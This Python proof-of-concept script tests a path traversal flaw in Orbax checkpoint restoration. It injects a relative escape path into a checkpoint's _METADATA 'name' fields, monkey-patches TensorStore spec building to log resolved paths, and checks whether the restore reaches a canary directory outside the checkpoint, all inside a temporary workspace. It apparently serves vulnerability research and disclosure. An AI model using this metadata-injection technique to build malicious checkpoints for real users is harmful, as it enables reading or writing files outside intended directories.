#!/usr/bin/env python3
"""
ORBAX PATH TRAVERSAL VULNERABILITY - EXECUTABLE PROOF OF CONCEPT
=================================================================

This script:
1. Creates a real Orbax checkpoint with a JAX array
2. Mutates the checkpoint metadata with path traversal payload
3. Attempts to restore the malicious checkpoint
4. Captures and displays the actual TensorStore spec
5. Verifies whether files outside the checkpoint root are accessed

REQUIREMENTS:
  pip install orbax-checkpoint tensorstore jax jaxlib flax numpy

EXECUTION:
  python poc_orbax_path_traversal_execution.py
"""

import os
import sys
import json
import shutil
import tempfile
import traceback
from pathlib import Path
from datetime import datetime

# Colors for output
class Color:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    BOLD = '\033[1m'
    END = '\033[0m'

def log_header(title):
    """Print formatted header."""
    print(f"\n{Color.BOLD}{Color.BLUE}{'='*80}{Color.END}")
    print(f"{Color.BOLD}{Color.BLUE}  {title}{Color.END}")
    print(f"{Color.BOLD}{Color.BLUE}{'='*80}{Color.END}\n")

def log_step(step_num, description):
    """Print formatted step."""
    print(f"{Color.BOLD}{Color.YELLOW}[STEP {step_num}] {description}{Color.END}")

def log_success(message):
    """Print success message."""
    print(f"{Color.GREEN}✓ {message}{Color.END}")

def log_error(message):
    """Print error message."""
    print(f"{Color.RED}✗ {message}{Color.END}")

def log_info(message):
    """Print info message."""
    print(f"{Color.BLUE}[*] {message}{Color.END}")

def log_code(code_text, language="text"):
    """Print code block."""
    print(f"\n{Color.BOLD}Code:{Color.END}")
    for line in code_text.strip().split('\n'):
        print(f"  {line}")
    print()

def main():
    log_header("ORBAX PATH TRAVERSAL VULNERABILITY - REAL EXECUTION TEST")
    
    # Step 1: Import and version check
    log_step(1, "Import required libraries and check versions")
    
    try:
        import jax
        import jax.numpy as jnp
        import numpy as np
        from orbax.checkpoint import Checkpointer, PyTreeCheckpointHandler
        import orbax.checkpoint as ocp
        from etils import epath
        import tensorstore as ts
        
        log_success(f"JAX version: {jax.__version__}")
        log_success(f"NumPy version: {np.__version__}")
        log_success(f"Orbax checkpoint imported successfully")
        log_success(f"TensorStore imported successfully")
        
    except ImportError as e:
        log_error(f"Import failed: {e}")
        log_error("Install with: pip install orbax-checkpoint tensorstore jax jaxlib flax numpy")
        return False
    
    # Step 2: Setup workspace
    log_step(2, "Create isolated test workspace")
    
    workspace = Path(tempfile.mkdtemp(prefix="orbax_traversal_poc_"))
    ckpt_dir = workspace / "legitimate_checkpoint"
    malicious_dir = workspace / "malicious_checkpoint"
    escape_probe_dir = workspace / "escape_probe_location"
    
    ckpt_dir.mkdir(parents=True)
    malicious_dir.mkdir(parents=True)
    escape_probe_dir.mkdir(parents=True)
    
    log_success(f"Workspace: {workspace}")
    log_success(f"Legitimate checkpoint dir: {ckpt_dir}")
    log_success(f"Malicious checkpoint dir: {malicious_dir}")
    log_success(f"Escape probe target dir: {escape_probe_dir}")
    
    # Create a canary file in escape location
    escape_canary = escape_probe_dir / "ESCAPE_PROBE_CANARY.txt"
    escape_canary.write_text("If you read this, path traversal succeeded!")
    log_info(f"Created canary file: {escape_canary}")
    
    # Step 3: Create legitimate checkpoint
    log_step(3, "Create legitimate Orbax checkpoint with JAX array")
    
    try:
        # Create sample data
        checkpoint_data = {
            'model': {
                'weights': jnp.array([[1.0, 2.0, 3.0], [4.0, 5.0, 6.0]], dtype=jnp.float32),
                'bias': jnp.array([0.1, 0.2, 0.3], dtype=jnp.float32)
            }
        }
        
        log_info(f"Checkpoint data structure:")
        log_info(f"  - model.weights shape: {checkpoint_data['model']['weights'].shape}")
        log_info(f"  - model.bias shape: {checkpoint_data['model']['bias'].shape}")
        
        # Save checkpoint
        checkpointer = Checkpointer(PyTreeCheckpointHandler())
        save_path = checkpointer.save(str(ckpt_dir), checkpoint_data)
        
        log_success(f"Checkpoint saved to: {save_path}")
        
        # List checkpoint contents
        ckpt_files = list(ckpt_dir.rglob("*"))
        log_info(f"Checkpoint contains {len(ckpt_files)} files:")
        for f in sorted(ckpt_files)[:10]:  # Show first 10
            rel_path = f.relative_to(ckpt_dir)
            print(f"    {rel_path}")
        
        # Find and read metadata
        metadata_file = ckpt_dir / "_METADATA"
        if metadata_file.exists():
            with open(metadata_file, 'r') as f:
                metadata_content = f.read()
            log_success(f"Found _METADATA file ({len(metadata_content)} bytes)")
            log_info("Original metadata (first 500 chars):")
            print(metadata_content[:500])
        else:
            log_info("No _METADATA file found - checking for other metadata formats...")
        
    except Exception as e:
        log_error(f"Failed to create legitimate checkpoint: {e}")
        traceback.print_exc()
        return False
    
    # Step 4: Copy and mutate checkpoint
    log_step(4, "Copy checkpoint and inject path traversal payload into metadata")
    
    try:
        # Copy entire checkpoint
        for item in ckpt_dir.iterdir():
            if item.is_dir():
                shutil.copytree(item, malicious_dir / item.name)
            else:
                shutil.copy2(item, malicious_dir / item.name)
        
        log_success(f"Checkpoint copied to: {malicious_dir}")
        
        # Find metadata file
        metadata_files = list(malicious_dir.glob("_METADATA")) + list(malicious_dir.glob("*/_METADATA"))
        
        if metadata_files:
            metadata_file = metadata_files[0]
            log_info(f"Found metadata file: {metadata_file}")
            
            # Read original metadata
            with open(metadata_file, 'r') as f:
                metadata = json.load(f)
            
            log_info("Original metadata structure:")
            print(json.dumps(metadata, indent=2)[:500])
            
            # INJECT TRAVERSAL PAYLOAD
            # Calculate relative path to escape probe
            relative_escape = os.path.relpath(escape_probe_dir / "escape_probe_data.zarr", malicious_dir)
            log_info(f"Calculated relative escape path: {relative_escape}")
            
            # Mutate metadata - inject traversal in array key
            if 'root' in metadata:
                # OCDBT format
                for key in metadata.get('root', {}).keys():
                    if isinstance(metadata['root'][key], dict) and 'name' in metadata['root'][key]:
                        original_name = metadata['root'][key]['name']
                        metadata['root'][key]['name'] = relative_escape
                        log_info(f"Mutated '{original_name}' → '{relative_escape}'")
            
            # Also try flattened format
            for key in list(metadata.keys()):
                if 'name' in str(metadata[key]):
                    if isinstance(metadata[key], dict) and 'name' in metadata[key]:
                        original_name = metadata[key]['name']
                        metadata[key]['name'] = relative_escape
                        log_info(f"Mutated '{original_name}' → '{relative_escape}'")
            
            # Write mutated metadata
            with open(metadata_file, 'w') as f:
                json.dump(metadata, f, indent=2)
            
            log_success("Metadata mutated with path traversal payload")
            log_info("Mutated metadata (first 500 chars):")
            print(json.dumps(metadata, indent=2)[:500])
        else:
            log_info("No _METADATA file found - checkpoint may use different format")
        
    except Exception as e:
        log_error(f"Failed to mutate checkpoint: {e}")
        traceback.print_exc()
        return False
    
    # Step 5: Instrument TensorStore spec building
    log_step(5, "Instrument build_kvstore_tspec to capture specs")
    
    captured_specs = []
    original_build_kvstore = None
    
    try:
        from orbax.checkpoint._src.serialization import tensorstore_utils as ts_utils
        
        # Save original function
        original_build_kvstore = ts_utils.build_kvstore_tspec
        
        def instrumented_build_kvstore_tspec(directory, name=None, **kwargs):
            """Wrapper to capture specs."""
            spec = original_build_kvstore(directory, name=name, **kwargs)
            captured_specs.append({
                'directory': directory,
                'name': name,
                'spec': spec,
                'kwargs': kwargs,
                'timestamp': datetime.now().isoformat()
            })
            log_info(f"TensorStore spec constructed:")
            log_info(f"  directory: {directory}")
            log_info(f"  name: {name}")
            log_info(f"  driver: {spec.get('driver', 'N/A')}")
            if 'path' in spec:
                log_info(f"  path: {spec['path']}")
                # Check if path escapes
                if not str(spec['path']).startswith(directory):
                    log_error(f"  ⚠️  PATH ESCAPES CHECKPOINT BOUNDARY!")
            print(f"\nFull spec:")
            print(json.dumps(spec, indent=2, default=str))
            return spec
        
        # Monkey-patch
        ts_utils.build_kvstore_tspec = instrumented_build_kvstore_tspec
        log_success("Instrumentation installed")
        
    except Exception as e:
        log_error(f"Failed to instrument: {e}")
        traceback.print_exc()
    
    # Step 6: Attempt restore
    log_step(6, "Attempt to restore malicious checkpoint")
    
    try:
        log_info(f"Restoring from: {malicious_dir}")
        
        # Try restore
        checkpointer = Checkpointer(PyTreeCheckpointHandler())
        restored = checkpointer.restore(str(malicious_dir))
        
        log_success("Checkpoint restored (no exception raised)")
        log_info(f"Restored data type: {type(restored)}")
        
        if isinstance(restored, dict):
            log_info(f"Restored keys: {list(restored.keys())}")
        
    except Exception as e:
        log_info(f"Restore raised exception: {type(e).__name__}: {e}")
        # This might be expected if path is invalid
    
    # Step 7: Check if escape was triggered
    log_step(7, "Check for evidence of checkpoint boundary escape")
    
    escape_detected = False
    
    try:
        # Check if canary was accessed
        if escape_canary.exists():
            log_info(f"Canary file still exists: {escape_canary}")
        
        # Check if files were created outside checkpoint
        escape_files = list(escape_probe_dir.glob("*"))
        if escape_files:
            log_error(f"FILES CREATED OUTSIDE CHECKPOINT BOUNDARY!")
            for f in escape_files:
                log_error(f"  {f}")
            escape_detected = True
        
        # Check captured specs
        log_info(f"\nCaptured {len(captured_specs)} TensorStore spec(s)")
        
        for i, spec_capture in enumerate(captured_specs):
            log_info(f"\n--- Spec {i+1} ---")
            spec = spec_capture['spec']
            directory = spec_capture['directory']
            name = spec_capture['name']
            
            log_info(f"Directory: {directory}")
            log_info(f"Name: {name}")
            
            # Extract path from spec
            spec_path = None
            if 'path' in spec:
                spec_path = spec['path']
            elif 'base' in spec and isinstance(spec['base'], dict) and 'path' in spec['base']:
                spec_path = spec['base']['path']
            
            if spec_path:
                log_info(f"Spec path: {spec_path}")
                
                # Check containment
                try:
                    spec_path_abs = os.path.abspath(spec_path)
                    dir_abs = os.path.abspath(directory)
                    
                    if not spec_path_abs.startswith(dir_abs):
                        log_error(f"PATH ESCAPE DETECTED!")
                        log_error(f"  Checkpoint dir: {dir_abs}")
                        log_error(f"  Spec path: {spec_path_abs}")
                        log_error(f"  Relative: {os.path.relpath(spec_path_abs, dir_abs)}")
                        escape_detected = True
                except Exception as e:
                    log_info(f"Could not verify containment: {e}")
            
            log_code(json.dumps(spec, indent=2, default=str))
    
    except Exception as e:
        log_error(f"Error during verification: {e}")
        traceback.print_exc()
    
    # Step 8: Summary
    log_step(8, "Summary and Findings")
    
    log_info(f"\nTest Execution Summary:")
    log_info(f"  Workspace: {workspace}")
    log_info(f"  Legitimate checkpoint: {ckpt_dir}")
    log_info(f"  Malicious checkpoint: {malicious_dir}")
    log_info(f"  Escape probe target: {escape_probe_dir}")
    log_info(f"  TensorStore specs captured: {len(captured_specs)}")
    log_info(f"  Path escape detected: {escape_detected}")
    
    if escape_detected:
        log_error("\n" + "="*80)
        log_error("VULNERABILITY CONFIRMED - PATH TRAVERSAL SUCCESSFUL")
        log_error("="*80)
        result = True
    else:
        log_info("\n" + "="*80)
        log_info("TEST COMPLETED - Check specs above for evidence")
        log_info("="*80)
        result = True
    
    # Cleanup
    log_step(9, "Cleanup")
    try:
        # Restore monkey-patch
        if original_build_kvstore:
            ts_utils.build_kvstore_tspec = original_build_kvstore
        
        # Keep workspace for inspection
        log_info(f"Workspace preserved for inspection: {workspace}")
        log_info(f"To cleanup: rm -rf {workspace}")
        
    except Exception as e:
        log_error(f"Cleanup error: {e}")
    
    return result

if __name__ == "__main__":
    try:
        success = main()
        sys.exit(0 if success else 1)
    except KeyboardInterrupt:
        log_error("\nTest interrupted by user")
        sys.exit(1)
    except Exception as e:
        log_error(f"\nUnexpected error: {e}")
        traceback.print_exc()
        sys.exit(1)
